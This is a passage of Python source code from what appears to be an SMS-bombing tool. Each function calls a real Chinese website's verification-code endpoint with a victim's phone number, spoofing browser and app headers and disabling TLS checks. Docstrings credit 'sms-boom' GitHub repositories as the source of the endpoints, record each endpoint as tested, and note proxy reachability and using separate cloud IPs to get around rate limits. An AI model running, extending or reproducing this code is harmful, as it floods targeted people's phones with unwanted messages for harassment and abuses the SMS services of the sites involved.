        logger.info(f'八点一课失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----八点一课{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict):
        d = j.get('data') or {}
        if str(j.get('code')) == '200' and str(d.get('back')) == '1':
            return body
        logger.info(f'八点一课：发送失败 {j.get("code")} {j.get("msg")}')
    return None


def rsks(tab, browser, phone, dry_run=True):
    """中国人事考试图书网（2026-12-24 实测）：https://rsks.class.com.cn/v3/msg/front/commons/getCaptcha

    来自 GitHub `him114514/himsend_sms-boom-` 的 `yzm/resource_1.py` 端点清单。
    纯 HTTP GET、无图形码：

      GET https://rsks.class.com.cn/v3/msg/front/commons/getCaptcha?mobile=<手机号>
      → {"msg":"发送成功","state":200,"timestamp":...}      成功
      → 非法号 12345: {"msg":"号码已禁用，请联系客服","state":255,...}  双测通过

    海外可达：新加坡代理 GET rsks.class.com.cn 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36 Edg/138.0.0.0'),
        'Referer': 'https://rsks.class.com.cn/register',
    })
    url = 'https://rsks.class.com.cn/v3/msg/front/commons/getCaptcha'

    if dry_run:
        try:
            r = sess.get('https://rsks.class.com.cn/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('中国人事考试图书网 dry-run 通过（官网可访问）')
            else:
                logger.info(f'中国人事考试图书网 dry-run：官网 {r.status_code}')
        except Exception as e:
            logger.info(f'中国人事考试图书网 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={'mobile': phone}, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'中国人事考试图书网失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----中国人事考试图书网{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('state')) == '200':
        return body
    if isinstance(j, dict):
        logger.info(f'中国人事考试图书网：发送失败 {j.get("state")} {j.get("msg")}')
    return None


def game9377(tab, browser, phone, dry_run=True):
    """9377游戏 H5 注册页（2026-12-24 实测）：http://www.9377.com/h5/register.php

    来自 GitHub `520Qiuyu/smsBoom` 的 `src/modules/sms-test-tool/endpoints.js`（173 条，源头 ilex7/sms-test-tool）
    里此前没测过的一条，纯 HTTP form、无第三方验证码 SDK：

      POST http://www.9377.com/h5/register.php
      form: do=register&cellphone=1&send_captcha=sent&tel=<手机号>
      → {"status":0,"msg":"发送成功"}          成功
      → 非法号 12345: {"status":1,"msg":"号码不正确"}   双测通过

    注册页标题「用户注册」，表单有 手机号码/验证码/短信验证码 字段。
    海外可达：新加坡代理 GET www.9377.com 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36 '
                       'MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI '
                       'MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x6309062b) '
                       'XWEB/9079'),
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'X-Requested-With': 'XMLHttpRequest',
        'Origin': 'http://www.9377.com',
        'Referer': 'http://www.9377.com/h5/register.php',
    })
    page = 'http://www.9377.com/h5/register.php'

    if dry_run:
        try:
            r = sess.get(page, timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('9377游戏 dry-run 通过（注册页可访问）')
            else:
                logger.info(f'9377游戏 dry-run：注册页 {r.status_code}')
        except Exception as e:
            logger.info(f'9377游戏 dry-run 异常 {type(e).__name__}')
        return None

    try:
        sess.get(page, timeout=(8, 20), verify=False)  # 取 SESSID cookie
    except Exception:
        pass
    try:
        r = sess.post(page, data={'do': 'register', 'cellphone': '1',
                                  'send_captcha': 'sent', 'tel': phone},
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'9377游戏失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----9377游戏{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('status')) == '0':
        return body
    if isinstance(j, dict):
        logger.info(f'9377游戏：发送失败 {j.get("status")} {j.get("msg")}')
    return None


def matefix(tab, browser, phone, dry_run=True):
    """企修通（2026-12-24 实测）：https://qxt.matefix.cn/api/wx/common/sendMsgCode

    来自 GitHub `520Qiuyu/smsBoom` 的 `src/modules/sms-test-tool/endpoints.js`（173 条，
    源头 ilex7/sms-test-tool）里此前没测过的一条，纯 HTTP GET、无图形码：

      GET https://qxt.matefix.cn/api/wx/common/sendMsgCode?mobile=<手机号>
      → {"code":200,"data":"","msg":"请求成功"}          成功
      → 非法号 12345: {"code":500,"data":"","msg":"短信发送失败手机号格式错误"}   双测通过

    站点：企修通（matefix.cn，B2B 办公物资智能服务平台）的微信端登录发码接口。
    海外可达：新加坡代理 GET qxt.matefix.cn 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Accept': 'application/json',
    })
    url = 'https://qxt.matefix.cn/api/wx/common/sendMsgCode'

    if dry_run:
        try:
            r = sess.get('https://qxt.matefix.cn/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('企修通 dry-run 通过（站点可访问）')
            else:
                logger.info(f'企修通 dry-run：{r.status_code}')
        except Exception as e:
            logger.info(f'企修通 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={'mobile': phone}, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'企修通失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----企修通{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '200':
        return body
    if isinstance(j, dict):
        logger.info(f'企修通：发送失败 {j.get("code")} {j.get("msg")}')
    return None


def unipus(tab, browser, phone, dry_run=True):
    """Unipus 外研社发票/证书服务（2026-12-24 实测）：http://ic.service.unipus.cn/cert/vcode

    来自 GitHub `520Qiuyu/smsBoom` 的 `src/modules/sms-test-tool/endpoints.js`（173 条，
    源头 ilex7/sms-test-tool）里最后一批没测过的条目，纯 HTTP GET、无图形码：

      GET http://ic.service.unipus.cn/cert/vcode
          ?phone=<手机号>&districtNumber=86&_t=<毫秒时间戳>&r=<随机4位>
      → {"success":true}                     成功
      → 非法号 12345: {"msg":"请填写合法的手机号"}   双测通过

    海外可达：新加坡代理 GET ic.service.unipus.cn 200（页面标题「开发票」）。
    """
    import random
    import time

    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36'),
        'Accept': '*/*',
        'Referer': 'http://ic.service.unipus.cn/',
    })
    url = 'http://ic.service.unipus.cn/cert/vcode'

    if dry_run:
        try:
            r = sess.get('http://ic.service.unipus.cn/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('Unipus dry-run 通过（站点可访问）')
            else:
                logger.info(f'Unipus dry-run：{r.status_code}')
        except Exception as e:
            logger.info(f'Unipus dry-run 异常 {type(e).__name__}')
        return None

    params = {'phone': phone, 'districtNumber': '86',
              '_t': str(int(time.time() * 1000)), 'r': str(random.randint(1000, 9999))}
    try:
        r = sess.get(url, params=params, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Unipus失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----Unipus{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and j.get('success') is True:
        return body
    if isinstance(j, dict):
        logger.info(f'Unipus：发送失败 {j.get("msg") or j.get("code")}')
    return None


def qijulive(tab, browser, phone, dry_run=True):
    """奇聚视讯（qijulive）注册短信接口（2026-12-24 实测）

    来自 GitHub `jie240/sms-load-text` 的 2.7MB 混淆脚本 `短信测压.py` 里 26 条端点之一，
    纯 HTTP GET、无图形码：

      GET https://api.qijulive.com/api/client/base/send_sms_code?mobile=<手机号>
      → {"message":"success","errorCode":0}                     成功
      → 非法号 12345: {"errorCode":"10000","message":"手机格式不正确"}   双测通过

    海外可达：新加坡代理 200（www.qijulive.com 为广西奇聚网络科技「奇异视频」）。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Accept': 'application/json, text/plain, */*',
    })
    url = 'https://api.qijulive.com/api/client/base/send_sms_code'

    if dry_run:
        try:
            r = sess.get('https://api.qijulive.com/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('Qijulive dry-run 通过（站点可访问）')
            else:
                logger.info(f'Qijulive dry-run：{r.status_code}')
        except Exception as e:
            logger.info(f'Qijulive dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={'mobile': phone}, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Qijulive失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----Qijulive{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('errorCode')) == '0':
        return body
    if isinstance(j, dict):
        logger.info(f'Qijulive：发送失败 {j.get("message") or j.get("errorCode")}')
    return None


def wandao(tab, browser, phone, dry_run=True):
    """丸岛（wandao.info）短信接口（2026-12-24 实测）

    来自 GitHub `jie240/sms-load-text` 的混淆脚本 `短信测压.py` 端点（同批 qijulive 已上线），
    纯 HTTP GET、无图形码：

      GET https://api.wandao.info/api/v1/front/auth/sms/<手机号>?defaultRegion=
      → {"code":0,"message":"成功","result":"短信发送成功","success":true}    成功
      → 非法号 12345: {"code":1,"message":"请输入正确的手机号[...]"}         双测通过

    海外可达：新加坡代理 200（www.wandao.info 标题「丸岛」）。
    注意：本机直连几次后返回 code -429「请求过于频繁」，云端为独立 IP。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Accept': 'application/json, text/plain, */*',
        'Referer': 'https://www.wandao.info/',
        'Origin': 'https://www.wandao.info',
    })

    if dry_run:
        try:
            r = sess.get('https://www.wandao.info/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('Wandao dry-run 通过（站点可访问）')
            else:
                logger.info(f'Wandao dry-run：{r.status_code}')
        except Exception as e:
            logger.info(f'Wandao dry-run 异常 {type(e).__name__}')
        return None

    url = 'https://api.wandao.info/api/v1/front/auth/sms/' + phone
    try:
        r = sess.get(url, params={'defaultRegion': ''}, timeout=(8, 30), verify=False)
    except Exception as e:
        logger.info(f'Wandao失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----Wandao{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and (str(j.get('code')) == '0' or j.get('success') is True):
        return body
    if isinstance(j, dict):
        logger.info(f'Wandao：发送失败 {j.get("message") or j.get("code")}')
    return None


def btbzwap(tab, browser, phone, dry_run=True):
    """包头市生育服务管理平台（btbzwap.wsxa.com:8092）短信接口（2026-12-24 实测）

    来自 GitHub `dinosaurerer/smsbomber` 的 index.html 内 200 条端点清单（Dino SMS bomber）。
    纯 HTTP GET、无图形码：

      GET http://btbzwap.wsxa.com:8092/userctrl/GetAjax.aspx?type=SendCheckCodeD&value01=<手机号>
      → {"isError":false,"data":"短信验证码已发送至您的手机199****5678，请输入6位数字的手机验证码：xxxxxx!"}  成功
      → 非法号 12345: {"isError":true,"error":"手机号不正确，请重新输入！"}   双测通过

    海外可达：新加坡代理 200（页面标题「包头市生育服务管理平台」）。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'X-Requested-With': 'XMLHttpRequest',
    })
    url = 'http://btbzwap.wsxa.com:8092/userctrl/GetAjax.aspx'

    if dry_run:
        try:
            r = sess.get('http://btbzwap.wsxa.com:8092/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('Btbzwap dry-run 通过（站点可访问）')
            else:
                logger.info(f'Btbzwap dry-run：{r.status_code}')
        except Exception as e:
            logger.info(f'Btbzwap dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={'type': 'SendCheckCodeD', 'value01': phone},
                     timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Btbzwap失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----Btbzwap{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and j.get('isError') is False:
        return body
    if isinstance(j, dict):
        logger.info(f'Btbzwap：发送失败 {j.get("error") or j.get("isError")}')
    return None


def zyjy(tab, browser, phone, dry_run=True):
    """山东省学生信息查询（zyjy.sdei.edu.cn）注册短信接口（2026-12-24 实测）

    来自 GitHub `520Qiuyu/smsBoom` 的 `src/modules/sms-test-tool/endpoints.js`
    （173 条，源头 ilex7/sms-test-tool）第 56 条，纯 HTTP POST JSON、无图形码：

      POST https://zyjy.sdei.edu.cn/xjxlq/api/sdzz/user/registrationCode
      json {"mobile": "<手机号>"}
      → {"code":0,"msg":"ok","desc":null,"data":null}                    成功
      → 非法号 12345: {"code":500,"msg":"获取验证码失败，请联系管理员"}   双测通过

    海外可达：新加坡代理 GET https://zyjy.sdei.edu.cn/xjxlq/ 200（标题「学生信息查询」）。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36'),
        'Accept': 'application/json, text/plain, */*',
        'Content-Type': 'application/json',
        'Origin': 'https://zyjy.sdei.edu.cn',
        'Referer': 'https://zyjy.sdei.edu.cn/xjxlq/',
    })
    url = 'https://zyjy.sdei.edu.cn/xjxlq/api/sdzz/user/registrationCode'

    if dry_run:
        try:
            r = sess.get('https://zyjy.sdei.edu.cn/xjxlq/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('Zyjy dry-run 通过（站点可访问）')
            else:
                logger.info(f'Zyjy dry-run：{r.status_code}')
        except Exception as e:
            logger.info(f'Zyjy dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, json={'mobile': phone}, timeout=(8, 50), verify=False)
    except Exception as e:
        logger.info(f'Zyjy失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----Zyjy{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '0':
        return body
    if isinstance(j, dict):
        logger.info(f'Zyjy：发送失败 {j.get("msg") or j.get("code")}')
    return None


def huace(tab, browser, phone, dry_run=True):
    """华测导航统一登录平台（auth.huace.cn）短信接口（2026-12-24 实测）

    来自 GitHub `him114514/himsend_sms-boom-` 的 `yzm/resource_1.py`（17 条端点）之一，
    纯 HTTP GET、无图形码：

      GET https://auth.huace.cn/api/v1/customers/actions/telephone-captcha
          ?telephone=<手机号>&country=%2B86&type=login_type
      → {"code":"SUCCESS","data":true,"msg":null}                      成功
      → 非法号 12345: {"code":"CP00301008","data":null,"msg":"发送短信异常"}  双测通过

    海外可达：新加坡代理 200（auth.huace.cn 标题「统一登录平台」）。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Accept': 'application/json, text/plain, */*',
        'Referer': 'https://auth.huace.cn/',
    })
    url = 'https://auth.huace.cn/api/v1/customers/actions/telephone-captcha'

    if dry_run:
        try:
            r = sess.get('https://auth.huace.cn/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('Huace dry-run 通过（站点可访问）')
            else:
                logger.info(f'Huace dry-run：{r.status_code}')
        except Exception as e:
            logger.info(f'Huace dry-run 异常 {type(e).__name__}')
        return None

    params = {'telephone': phone, 'country': '+86', 'type': 'login_type'}
    try:
        r = sess.get(url, params=params, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Huace失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----Huace{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and j.get('code') == 'SUCCESS':
        return body
    if isinstance(j, dict):
        logger.info(f'Huace：发送失败 {j.get("msg") or j.get("code")}')
    return None


def xiezuocat(tab, browser, phone, dry_run=True):
    """秘塔写作猫（xiezuocat.com）注册短信接口（2026-12-24 实测）

    来自 GitHub `him114514/himsend_sms-boom-` 的 `yzm/resource_1.py`（17 条端点）之一，
    纯 HTTP POST JSON、无图形码：

      POST https://xiezuocat.com/verify?type=signup
      json {"phone": "86-<手机号>"}
      → {"code":0,"msg":"success"}                            成功
      → 非法号 12345: {"code":2701,"msg":"手机号格式填写错误"}   双测通过

    海外可达：新加坡代理 GET xiezuocat.com 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36 Edg/138.0.0.0'),
        'Accept': 'application/json, text/plain, */*; charset=utf-8',
        'Content-Type': 'application/json',
        'Referer': 'https://xiezuocat.com/',
    })
    url = 'https://xiezuocat.com/verify'

    if dry_run:
        try:
            r = sess.get('https://xiezuocat.com/', timeout=(8, 20), verify=False)
            if r.status_code == 200:
                logger.info('Xiezuocat dry-run 通过（站点可访问）')
            else:
                logger.info(f'Xiezuocat dry-run：{r.status_code}')
        except Exception as e:
            logger.info(f'Xiezuocat dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, params={'type': 'signup'}, json={'phone': '86-' + phone},
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Xiezuocat失败：请求异常 {type(e).__name__}: {e}')
        return None
    body = (r.text or '').strip()
    logger.info(f'----Xiezuocat{mask_phone(phone)}----：{body[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '0':
        return body
    if isinstance(j, dict):
        logger.info(f'Xiezuocat：发送失败 {j.get("msg") or j.get("code")}')
    return None



def sdbao(tab, browser, phone, dry_run=True):
    """sdbao（api.sdbao.com）注册短信接口（2026-12-25 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py（250 条 send_XXX 捕获重放）send_013，
    纯 HTTP POST JSON、无图形码：

      POST https://api.sdbao.com/api/account/v3/verify-code-send
      json {"mobile": "<手机号>", "key": "REG-CFANPBDE", "app-time": "<毫秒>", ...}
      → {"code":0,"msg":null,"data":null}                 成功
      → 非法号 12345: {"code":1,"msg":"mobile格式错误"}     双测通过

    海外可达：新加坡代理 POST 200。
    """
    import time

    import requests

    now = str(int(time.time() * 1000))
    common = {
        'api-version': '2',
        'app-time': now,
        'appVersion': '3.9.6',
        'AuthorizationV2': '',
        'app-id': 'android',
        'channelType': 'app_android_oppo',
        'deviceId': '19f6882bf5abd894',
        'platform': '3',
        'uniqueId': '19f6882bf5abd894',
        'user-agent': '[Wifi;RMX3708;Android;34;1240*2660*560;app_android_oppo;zh]',
    }
    body = dict(common)
    body.update({'mobile': phone, 'key': 'REG-CFANPBDE'})
    headers = dict(common)
    headers.update({
        'Content-Type': 'application/json; charset=UTF-8',
        'Host': 'api.sdbao.com',
        'Connection': 'Keep-Alive',
        'Accept-Encoding': 'gzip',
    })
    url = 'https://api.sdbao.com/api/account/v3/verify-code-send'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.sdbao.com/', timeout=(8, 20), verify=False)
            logger.info(f'Sdbao dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Sdbao dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, json=body, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Sdbao失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Sdbao{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '0':
        return text
    if isinstance(j, dict):
        logger.info(f'Sdbao：发送失败 {j.get("msg") or j.get("code")}')
    return None


def mysmp(tab, browser, phone, dry_run=True):
    """mysmp（www.mysmp.cn）短信接口（2026-12-25 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py（250 条 send_XXX 捕获重放）send_019，
    纯 HTTP POST form、无图形码：

      POST https://www.mysmp.cn/xhaiapi/apiservice/auth/sendAuthCode
      form {"mobile": "<手机号>", "type": "1"}   + apiInfo 请求头
      → {"code":200,"message":"success"}                        成功
      → 非法号 12345: {"code":1,"message":"…无效的手机号"}       双测通过

    海外可达：新加坡代理 POST 200。
    """
    import json

    import requests

    api_info = json.dumps({
        'appId': '1', 'brand': 'luoyue', 'buildVersion': '1', 'channel': '4',
        'model': 'PJE110', 'osInfo': '', 'phone': '', 'plat': 'android',
        'platformCode': 'android', 'version': '1.0.0', 'userId': 0,
    }, separators=(',', ':'))
    headers = {
        'User-Agent': 'okhttp-okgo/jeasonlzy',
        'Connection': 'Keep-Alive',
        'Accept-Encoding': 'gzip',
        'Accept-Language': 'zh-CN,zh;q=0.8',
        'apiInfo': api_info,
        'Authorization': '',
    }
    url = 'https://www.mysmp.cn/xhaiapi/apiservice/auth/sendAuthCode'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.mysmp.cn/', timeout=(8, 20), verify=False)
            logger.info(f'Mysmp dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Mysmp dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={'mobile': phone, 'type': '1'}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Mysmp失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Mysmp{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '200':
        return text
    if isinstance(j, dict):
        logger.info(f'Mysmp：发送失败 {j.get("message") or j.get("code")}')
    return None


def sdyts(tab, browser, phone, dry_run=True):
    """sd-yts（www.sd-yts.com）短信接口（2026-12-25 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py（250 条 send_XXX 捕获重放）send_232，
    纯 HTTP POST form、无图形码：

      POST https://www.sd-yts.com/api/auth/sms
      form {"mobile": "<手机号>"}   + token: "" 请求头
      → {"code":200,"msg":"发送成功","data":{}}                    成功
      → 非法号 12345: {"code":500,"msg":"手机号必须为11位手机号码"}  双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'token': '',
        'user-agent': ('Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) '
                       'AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 '
                       'Safari/537.36 (Immersed/28.0) Html5Plus/1.0'),
        'Content-Type': 'application/x-www-form-urlencoded',
        'Host': 'www.sd-yts.com',
        'Connection': 'Keep-Alive',
        'Accept-Encoding': 'gzip',
    }
    url = 'https://www.sd-yts.com/api/auth/sms'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.sd-yts.com/', timeout=(8, 20), verify=False)
            logger.info(f'Sdyts dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Sdyts dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={'mobile': phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Sdyts失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Sdyts{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '200':
        return text
    if isinstance(j, dict):
        logger.info(f'Sdyts：发送失败 {j.get("msg") or j.get("code")}')
    return None


def homedoctor(tab, browser, phone, dry_run=True):
    """好医生（homedoctor.grdoc.org）短信接口（2026-12-25 实测）

    来自 GitHub `ceamcel/vibeBoom` 的 `main/smsboom.py` requests_config 列表（74 条），
    纯 HTTP POST JSON、无图形码：

      POST https://homedoctor.grdoc.org/api/common/captcha/send
      json {"token": "69052a…", "role": "user", "scene": 1, "telephone": "<手机号>"}
      → {"code":200,"message":"OK","data":null}                    成功
      → 非法号 12345: {"code":415,"message":"手机号格式不正确"}    双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Content-Type': 'application/json',
    })
    url = 'https://homedoctor.grdoc.org/api/common/captcha/send'

    if dry_run:
        try:
            r = sess.get('https://homedoctor.grdoc.org/', timeout=(8, 20), verify=False)
            logger.info(f'Homedoctor dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Homedoctor dry-run 异常 {type(e).__name__}')
        return None

    data = {
        'token': '69052a2a113affd66a7fb294ec6cb2221ac8ba430ebf1ea1572317fc898772d4',
        'role': 'user',
        'scene': 1,
        'telephone': phone,
    }
    try:
        r = sess.post(url, json=data, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Homedoctor失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Homedoctor{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '200':
        return text
    if isinstance(j, dict):
        logger.info(f'Homedoctor：发送失败 {j.get("message") or j.get("code")}')
    return None


def dingdong(tab, browser, phone, dry_run=True):
    """叮咚（api.dingdong.lrswlkj.com）登录短信接口（2026-12-25 实测）

    来自 GitHub `ceamcel/vibeBoom` 的 `main/smsboom.py` requests_config 列表（74 条），
    纯 HTTP POST JSON、无图形码：

      POST https://api.dingdong.lrswlkj.com/auth/sendLoginMobileCode
      json {"mobile": "<手机号>", "type": 0}
      → {"code":0,"msg":"success","show":1,"time":…,"data":[]}      成功
      → 非法号 12345: {"code":1,"msg":"手机号码格式不正确"}         双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Content-Type': 'application/json',
    })
    url = 'https://api.dingdong.lrswlkj.com/auth/sendLoginMobileCode'

    if dry_run:
        try:
            r = sess.get('https://api.dingdong.lrswlkj.com/', timeout=(8, 20), verify=False)
            logger.info(f'Dingdong dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Dingdong dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, json={'mobile': phone, 'type': 0}, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Dingdong失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Dingdong{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '0':
        return text
    if isinstance(j, dict):
        logger.info(f'Dingdong：发送失败 {j.get("msg") or j.get("code")}')
    return None


def niuxuezhang(tab, browser, phone, dry_run=True):
    """牛学张（apis.niuxuezhang.cn）短信接口（2026-12-25 实测）

    来自 GitHub `ceamcel/vibeBoom` 的 `main/smsBoomAndPhoneBoom.py`（138 域名 GET 列表），
    纯 HTTP GET、无图形码：

      GET https://apis.niuxuezhang.cn/v1/sms-code?phone=<手机号>
      → {"status":200,"msg":""}                            成功
      → 非法号 12345: {"status":401,"msg":"电话号码格式错误"}  双测通过

    海外可达：新加坡代理 GET 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
